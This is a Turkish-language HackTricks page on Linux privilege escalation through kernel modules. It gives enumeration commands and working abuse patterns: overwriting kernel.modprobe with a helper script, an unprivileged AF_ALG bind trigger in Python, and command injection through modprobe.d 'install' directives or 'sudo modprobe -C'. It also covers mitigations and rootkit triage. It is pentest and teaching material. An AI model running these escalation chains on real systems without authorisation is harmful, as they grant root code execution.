# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>Çekirdek Modülleri ve modprobe Suistimali

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>Çekirdek modülü ve modül yükleme yanlış yapılandırmaları

Çekirdek modülü desteği, Linux ayrıcalık yükseltme incelemelerinde yüksek etkili bir alandır. İmzasız modüllerle ilgili her iletiyi tek başına istismar edilebilir olarak değerlendirmeyin; bunun yerine pratik soruları yanıtlamak için kullanın.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- Mevcut kullanıcı `sudo`, yetenekler veya yazılabilir bir yardımcı program yolu üzerinden modül yükleyebilir mi?
- Modül yükleme hâlâ etkin mi?
- Modül imzası zorunluluğu devre dışı mı?
- Modül dizinleri, modül dosyaları veya `modprobe.d` yapılandırma yolları yazılabilir mi?<sup>[[16]](#references)</sup>
- Ne olduğunu doğrulamak için çekirdek günlükleri okunabilir mi?

Hızlı ön incelemeye aşağıdaki modül durumu, imza, günlük kaydı ve modül ağacı kontrolleriyle başlayın.<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- `modules_disabled=1`, modüllerin yüklenemeyeceği veya kaldırılmayacağı ve yeniden başlatılana kadar değerin `0` olarak sıfırlanamayacağı anlamına gelir.<sup>[[1]](#references)</sup>
- Çekirdek komut satırında `module.sig_enforce=1` olması veya `CONFIG_MODULE_SIG_FORCE=y` ayarı, geçerli biçimde imzalanmış modülleri zorunlu kılar; aksi takdirde imzasız modüller yüklenebilir ve çekirdeği taint durumuna sokabilir.<sup>[[2]](#references)</sup>
- `dmesg_restrict=0`, `dmesg` için herhangi bir kısıtlama getirmez; değer `1` olduğunda erişim için `CAP_SYSLOG` gerekir.<sup>[[1]](#references)</sup>
- `/lib/modules/$(uname -r)/` altındaki yazılabilir yollar tehlikelidir; çünkü modülleri yüklerken `modprobe` bu ağacı ve bağımlılık verilerini arar.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>Modül yükleme ve çekirdek çıktısını okuma

Yerel bir modülü yüklemek için geçerli izniniz varsa `insmod`, sağladığınız tam `.ko` dosyasını ekler. Modülün init işlevi yükleme sırasında çalışır ve `printk()` ile yazılan iletiler, normalde `dmesg` kullanılarak okunan çekirdek günlük arabelleğine gönderilir.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

Asgari bir inceleme iş akışında meta verileri incelemek için `modinfo`; modülü yükleyip kaldırmak için `insmod` ve `rmmod`; yüklenmiş durumu doğrulamak için `lsmod`; çekirdek günlüklerini incelemek için de `dmesg` kullanılır.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

`sudo -l`, `insmod`, `modprobe` veya bunları saran bir yardımcı programın çalıştırılmasına izin veriyorsa, bunu kritik olarak değerlendirin: `sudo -l`, komutu çalıştıran kullanıcının ayrıcalıklarını listeler ve çekirdek modülü yüklemek `CAP_SYS_MODULE` gerektirir. Doğrudan yetenek tabanlı yollar için [Linux yetenekleri](../interesting-files-permissions/linux-capabilities.md#cap_sys_module) sayfasına bakın.<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>sudo ile izin verilen `insmod`

Kullanıcının `insmod` çalıştırmasına izin veren bir sudo kuralı, sıradan bir yönetim yardımcısına izin vermekle karşılaştırılamaz. Modülün başlatma kodu ekleme işleminin parçası olarak çalışır; bu nedenle incelemede sorulması gereken pratik soru, kullanıcının yüklenen modülü seçip seçemeyeceği veya değiştirebilip değiştiremeyeceğidir.<sup>[[3]](#references)</sup>

Aşağıdaki genel inceleme akışı, aday bir modül için inceleme, yükleme, durum, günlük ve kaldırma kontrollerini yineler.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

Kullanıcı herhangi bir `.ko` dosyası sağlayabiliyorsa, yetkili bir değerlendirmede bu kural tam sistem ele geçirilmesine olanak tanıyor kabul edilmelidir. Daha güvenli bir operasyonel yaklaşım, modül yükleme yetkisini sudo üzerinden devretmekten kaçınmaktır; bu kaçınılmazsa tam yolu, sahipliği, izinleri, imzalama politikasını ve kaldırma iş akışını kısıtlayın.<sup>[[3]](#references)[[10]](#references)</sup>

Kontrollü bir laboratuvarda zararsız bir modül derleme örüntüsü için aşağıda asgari bir kaynak dosyası ve Makefile gösterilmiştir; `make -C /lib/modules/$(uname -r)/build M=$PWD` biçimi, harici modüller için belgelenmiş kernel kbuild iş akışını izler.<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

Yalnızca yetkili bir laboratuvarda derleyip yükleyin; kbuild harici modülü derler, yükleme/kaldırma komutları ise kernel modül arayüzlerini çağırır.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>`kernel.modprobe` / `modprobe_path` kötüye kullanım denetimleri

`kernel.modprobe`, kernelin modül otomatik yükleme isteklerinde çalıştırdığı kullanıcı alanı yardımcısını belirtir; bu sysctl, açık modül eklemeyi değil otomatik yüklemeyi etkiler. Bir saldırgan bunu yazılabilir bir yürütülebilir dosya yoluna değiştirebilir ve bir modül isteğini tetikleyebilirse, bu yardımcı ayrıcalıklı kod yürütme yolu hâline gelir. Boş dizeye ayarlamak otomatik yükleme isteklerini devre dışı bırakır; `CONFIG_STATIC_USERMODEHELPER=y` ise boş olmayan bir değer, derleme sırasında belirlenen statik yardımcı yolu tarafından geçersiz kılınır.<sup>[[1]](#references)</sup>

Geçerli yardımcı yolunu kernel sysctl arayüzü üzerinden kontrol edin ve hedefin sahipliğini ve izin kipini inceleyin.<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

Sysctl'nin, devredilmiş sudo kurallarının veya dosya yeteneklerinin etkilenip etkilenemeyeceğini kontrol edin.<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

Aşağıdaki yalnızca laboratuvarda kullanılacak örüntü, yardımcı yolunu değiştirip belgelenmiş bir modül otomatik yükleme isteğini tetikler; bunu yalnızca yalıtılmış ve yetkili bir sistemde kullanın.<sup>[[1]](#references)</sup>

Güncel Linux kernellerinde, genel amaçlı tetikleyici olarak bilinmeyen bir yürütülebilir dosya kullanmayın: eski özel ikili biçim modül otomatik yükleme özelliği Linux 6.14'te kaldırılmıştır; kernel belgeleri ise bilinmeyen bir dosya sistemi türünü modül otomatik yükleme isteği yolu olarak tanımlar.<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

Güçlendirilmiş sistemlerde, izinler ayrıcalıksız kullanıcıların `kernel.modprobe` üzerine yazmasını engelliyorsa, yardımcı yolu yazılabilir değilse veya modül otomatik yükleme devre dışıysa bu işlem başarısız olmalıdır.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>Ayrıcalıksız AF_ALG otomatik yükleme tetikleyicisi

Yukarıdaki dosya sistemi tetikleyicisi, ayrıcalıklı `mount` komutunu kullanır.<sup>[[1]](#references)</sup> AF_ALG soketlerinin kullanılabildiği yerlerde, ayrıcalıksız bir kullanıcı bunun yerine, bilerek var olmayan bir türe bağlayabilir.<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()` ardından `algif-<type>` isteğini `request_module()` üzerinden iletir; bu da yapılandırılmış modül yardımcısını çağırır.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Bu yöntem, Linux 6.14'te eski bilinmeyen ikili biçim otomatik yükleme özelliğinin kaldırılmasından sonra da çalışır.<sup>[[11]](#references)[[17]](#references)</sup> Tür mevcut olmadığından `bind()` çağrısının başarısız olması beklenir; soketin dönüş değeri yerine yardımcının yan etkisini kontrol edin.<sup>[[17]](#references)[[18]](#references)</sup>

Yetkili bir laboratuvarda önce denetimli yardımcıyı veya `modprobe.d` kuralını hazırlayın, ardından `sudo` ya da `CAP_SYS_MODULE` kullanmadan tek bir isteği tetikleyin.<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6 ve üzeri, AF_ALG `(type, name)` bağlama demetini kabul eder.<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

Bu yol, kullanılabilir bir AF_ALG soketi ve boş olmayan bir `kernel.modprobe` gerektirir.<sup>[[1]](#references)[[18]](#references)</sup> `/proc/sys/crypto/af_alg_restrict` bulunan kernellerde, `2` değeri AF_ALG soketi oluşturulmasını devre dışı bırakır; `1` değeri algoritmaları kısıtlar ancak `alg_bind()` içindeki eksik tür isteğini engellemez.<sup>[[18]](#references)[[21]](#references)</sup> Bir LSM, yardımcı çağrılmadan önce modül isteğini reddedebilir.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>Yazılabilir `modprobe.d` yapılandırması ve `sudo modprobe -C`

Bir modülü çözümlemeden önce `modprobe`, yapılandırma dizinlerindeki `.conf` dosyalarını öncelik sırasına göre okur; bu dizinlere `/etc/modprobe.d`, `/run/modprobe.d`, `/usr/local/lib/modprobe.d`, `/usr/lib/modprobe.d` ve `/lib/modprobe.d` dahildir. Daha yüksek öncelikli bir dizindeki aynı adlı dosya, daha düşük öncelikli dizindeki dosyayı gölgeler. Daha da önemlisi, bir `install <module> <command>` yönergesi bu modülü eklemek **yerine** isteğe bağlı bir kabuk komutu çalıştırır. Dolayısıyla yazılabilir bir yapılandırma yolu, daha sonra ayrıcalıklı `modprobe` çağrısı yapan kullanıcının kimlik bilgileriyle komut yürütülmesine yol açabilir; kernel modül imza zorlaması bu kullanıcı alanı komutunun kimliğini doğrulamaz.<sup>[[16]](#references)</sup>

Dizin ve dosya izinlerini denetleyin, ardından etkin yapılandırmayı inceleyin. `modprobe -n -v`, çözümlemeyi incelemek için güvenlidir; çünkü deneme çalıştırma modu modülü yüklemez ve bir `install`/`remove` komutunu yürütmez. Eski `--showconfig` yazımı yerine `modprobe -c` kullanın; güncel kmod belgeleri eski yazımın kmod 36'dan sonra kaldırılacağını belirtiyor.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

`modprobe` için kısıtlanmamış bir sudo kuralı, keyfî `.ko` dosyaları imza doğrulamasından geçemese bile istismar edilebilir: `-C`, saldırganın denetimindeki bir yapılandırma dizinini seçer ve bu dizindeki bir `install` komutu sudo ile başlatılan süreç tarafından yürütülebilir.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

Çekirdeğin yardımcı sürecinin görebildiği bir `modprobe.d` dizini yazılabiliyorsa, aynı [AF_ALG otomatik yükleme tetikleyicisi](#unprivileged-af_alg-autoload-trigger) bir `install algif-htprobe` yönergesini hemen çalıştırabilir; bir yöneticinin `modprobe` çağırmasını beklemeden.<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> Yetkili bir laboratuvar ortamında, yazılabilir bir `.conf` dosyasına zararsız bir işaretleyici komut yerleştirin, çözümlemeyi `modprobe -n -v algif-htprobe` ile doğrulayın ve ardından yukarıdaki tetikleyiciyi çalıştırın.<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1` ve modül imza zorunluluğu modül yüklenmesini engeller; ancak bu kullanıcı alanındaki `install` komutunu engellemez; boş bir `kernel.modprobe` değeri ya da engellenmiş bir AF_ALG yolu bu otomatik yükleme yöntemini önler.<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

Azaltma için sudo üzerinden bağımsız argümanlarla kullanılabilen `modprobe` yetkisi vermeyin, tüm yapılandırma dizinlerinin sahibi root olsun ve bu dizinler yazılabilir olmasın; beklenmeyen `install`/`remove` yönergelerini inceleyin. Güvenilir bir yönetim iş akışında tek bir modül için bu yönergelerin atlanması gerektiğinde, `modprobe --ignore-install` belirtilen modüle ait yönergeleri yok sayar; ancak bağımlılıkların kendi komutları olabilir.<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>Yazılabilir `/lib/modules` denetimi

Yazılabilir modül dizinleri, `modprobe`'un daha sonra nasıl çağrıldığına bağlı olarak modül değiştirmeye, kötü amaçlı modül yerleştirmeye veya otomatik yükleme istismarına olanak sağlayabilir; `modprobe`, modülleri çözümlerken `/lib/modules/$(uname -r)` dizininde arama yapar ve bağımlılık verilerini kullanır.<sup>[[8]](#references)</sup>

Etkin çekirdek sürümünün modül ağacındaki yazılabilir modül dosyalarını ve bağımlılık/diğer ad meta verilerini inceleyin.<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

Yazılabilir modül içeriği bulursanız, `modprobe`'un bağımlılıkları nasıl çözdüğünü ve `modinfo`'nun modül meta verilerini nasıl bildirdiğini inceleyin.<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

Savunmaya yönelik notlar:

- `/lib/modules` dizininin sahibi `root:root` olsun ve kullanıcılar tarafından yazılamasın.<sup>[[8]](#references)</sup>
- İşletim açısından mümkün olduğunda, açılıştan sonra `kernel.modules_disabled=1` ayarını yapın.<sup>[[1]](#references)</sup>
- Yüklenebilir modül gerektiren sistemlerde modül imzalarını zorunlu kılın.<sup>[[2]](#references)</sup>
- `/proc/sys/kernel/modprobe`, `/lib/modules` ve `modprobe.d` yapılandırma dizinlerine yapılan yazma işlemlerini ve beklenmeyen `insmod`/`modprobe` çalıştırmalarını izleyin.<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>Modül tabanlı rootkit ilk değerlendirmesi

Kötü amaçlı bir modül; süreçleri ve dosyaları gizlemek, trafiği başka yöne yönlendirmek veya gizli bilgileri ele geçirmek için sistem çağrılarını, VFS ya da `/proc` görünümlerini, ağ yollarını veya kimlik bilgisi denetimlerini kancalayabilir. Ayrıca `lsmod` tarafından gösterilen modül listesinden kendini çıkarabilir. Kalıcılık; `modprobe.d` takma adları veya yükleme kuralları, `/etc/modules-load.d`, bir systemd birimi, initramfs içeriği ya da meşru bir `.ko` dosyasının değiştirilmesi yoluyla sağlanabilir. Olağan bir `lsmod` çıktısı yararlı bir kanıttır; ancak çekirdek düzeyindeki bir ihlal, çekirdeğin sağladığı listeleri güvenilmez hâle getirebilir. Yüklenmiş modülleri, diskteki dosyaları, önyükleme yapılandırmasını, modül yükleme günlüklerini ve güvenilir harici telemetriyi karşılaştırın.

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

Beklenmeyen modül adlarını, yolları, bağımlılıkları, imzaları ve yüklenme sürelerini inceleyin. Çekirdek taint uyarıları ve imzasız modül iletileri, rootkit kanıtı değil, araştırma ipuçlarıdır. Rootkit'ten şüpheleniliyorsa, canlı çekirdek çıktısına güvenmeden önce kanıtları güvenilir bir imajdan veya kurtarma ortamından toplayın. [Çekirdek güvenlik açığı değerlendirmesi](kernel-vulnerability-assessment.md) sayfasında, tracefs ve sabitlenmiş BPF nesneleri dâhil olmak üzere yapılandırma ve tanılama bilgilerinin açığa çıkması ele alınır.



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [/proc/sys/kernel/ belgeleri — Linux Çekirdeği belgeleri](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [Çekirdek modülü imzalama olanağı — Linux Çekirdeği belgeleri](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [Sürücülerin Temelleri — Linux Çekirdeği belgeleri](https://docs.kernel.org/driver-api/basics.html)
- [6] [printk ile ileti günlüğü kaydı — Linux Çekirdeği belgeleri](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [Harici Modüller Oluşturma — Linux Çekirdeği belgeleri](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] ['execve-v6.14-rc1' etiketini birleştirme — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [modprobe_path tekniğini yeniden canlandırma: search_binary_handler() yamasını aşma — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [AF_ALG bağlama ve modül isteği — Linux çekirdek kaynak kodu](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [Modül yardımcı programının çağrılması — Linux çekirdek kaynak kodu](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — Python belgeleri](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — Linux çekirdeği belgeleri](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
